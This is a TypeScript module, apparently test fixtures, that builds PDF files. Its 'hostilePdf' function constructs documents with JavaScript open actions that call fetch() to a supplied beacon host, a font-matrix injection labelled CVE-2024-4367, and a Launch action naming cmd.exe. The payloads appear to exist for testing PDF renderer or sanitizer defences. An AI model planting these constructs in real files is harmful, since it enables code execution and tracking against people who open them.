export function pdfOf(objects: readonly string[], rootRef = '1 0 R'): Buffer {
  let out = '%PDF-1.7\n%\xE2\xE3\xCF\xD3\n';
  const offsets: number[] = [];
  objects.forEach((body, i) => {
    offsets.push(Buffer.byteLength(out, 'latin1'));
    out += `${String(i + 1)} 0 obj\n${body}\nendobj\n`;
  });
  const xref = Buffer.byteLength(out, 'latin1');
  out += `xref\n0 ${String(objects.length + 1)}\n0000000000 65535 f \n`;
  for (const at of offsets) out += `${String(at).padStart(10, '0')} 00000 n \n`;
  out += `trailer\n<< /Size ${String(objects.length + 1)} /Root ${rootRef} >>\nstartxref\n${String(xref)}\n%%EOF\n`;
  return Buffer.from(out, 'latin1');
}

function stream(contents: string, extra = ''): string {
  return `<< /Length ${String(Buffer.byteLength(contents, 'latin1'))}${extra} >>\nstream\n${contents}\nendstream`;
}

export function ordinaryPdf(words: string): Buffer {
  return pdfOf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    stream(`BT /F1 24 Tf 72 700 Td (${words}) Tj ET`),
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
  ]);
}

export function hostilePdf(beacon: string, words: string): Buffer {
  const js = (path: string): string => `(fetch\\('${beacon}/${path}'\\); app.alert\\('x'\\);)`;
  return pdfOf([
    `<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R /Names << /JavaScript << /Names [(boot) 7 0 R] >> >> >>`,
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /AA << /O 8 0 R >> /Annots [9 0 R 10 0 R] >>`,
    stream(`BT /F1 24 Tf 72 700 Td (${words}) Tj ET`),
    `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /FontMatrix [0.001 0 0 0.001 0 (0\\); fetch\\('${beacon}/cve-2024-4367'\\); //)] >>`,
    `<< /S /JavaScript /JS ${js('open-action')} >>`,
    `<< /S /JavaScript /JS ${js('names-javascript')} >>`,
    `<< /S /JavaScript /JS ${js('page-open')} >>`,
    `<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /A << /S /URI /URI (${beacon}/uri-link) >> >>`,
    `<< /Type /Annot /Subtype /Link /Rect [0 0 300 300] /A << /S /Launch /F (${beacon}/launch) /Win << /F (cmd.exe) >> >> >>`,
  ]);
}

export function pagesPdf(words: readonly string[]): Buffer {
  const pages = words.map((_, i) => `${String(3 + i * 2)} 0 R`).join(' ');
  const objects = ['<< /Type /Catalog /Pages 2 0 R >>', `<< /Type /Pages /Kids [${pages}] /Count ${String(words.length)} >>`];
  const font = 3 + words.length * 2;
  words.forEach((text, i) => {
    objects.push(
      `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents ${String(4 + i * 2)} 0 R /Resources << /Font << /F1 ${String(font)} 0 R >> >> >>`,
    );
    objects.push(stream(`BT /F1 24 Tf 72 700 Td (${text}) Tj ET`));
  });
  objects.push('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>');
  return pdfOf(objects);
}

export function wordsInPdf(bytes: Buffer, inflate: (data: Buffer) => Buffer): string {
  const text = bytes.toString('latin1');
  const parts = [text];
  for (const match of text.matchAll(/stream\r?\n([\s\S]*?)\r?\nendstream/g)) {
    try {
      parts.push(inflate(Buffer.from(match[1] ?? '', 'latin1')).toString('latin1'));
    } catch { /* ignored */ }
  }
  return parts.join('\n');
}
